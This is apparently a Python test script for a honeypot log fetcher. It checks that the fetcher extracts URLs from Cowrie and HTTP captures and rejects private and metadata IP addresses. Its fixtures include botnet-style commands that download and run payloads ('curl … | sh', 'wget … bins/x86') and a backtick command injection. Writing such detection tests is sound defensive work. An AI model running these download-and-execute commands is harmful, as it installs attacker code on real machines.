#!/usr/bin/env python3
"""Self-check (no network): python3 test_fetcher.py"""
import base64

from fetcher import public_ip, urls_in

cmd = {"eventid": "cowrie.command.input", "input": "cd /tmp; wget -q http://203.0.113.5:8080/bins/x86 -O x; curl 198.51.100.7/a.sh | sh"}
assert urls_in("cowrie", cmd) == {"http://203.0.113.5:8080/bins/x86", "198.51.100.7/a.sh"}
assert urls_in("cowrie", {"eventid": "cowrie.login.failed", "input": "http://x.example/a"}) == set()
payload = b"GET /?c=wget+x HTTP/1.1\r\nHost: http://ignored.example/x\r\n\r\ncmd=`wget http://203.0.113.9/m.sh`"
assert urls_in("catchall", {"data": base64.b64encode(payload).decode()}) == {"http://203.0.113.9/m.sh"}
for bad in ("127.0.0.1", "10.1.2.3", "169.254.169.254", "192.168.1.1", "172.30.0.2", "localhost"):
    try:
        public_ip(bad)
        raise SystemExit(f"{bad} was accepted")
    except ValueError:
        pass
assert public_ip("1.1.1.1") == "1.1.1.1"
print("ok")
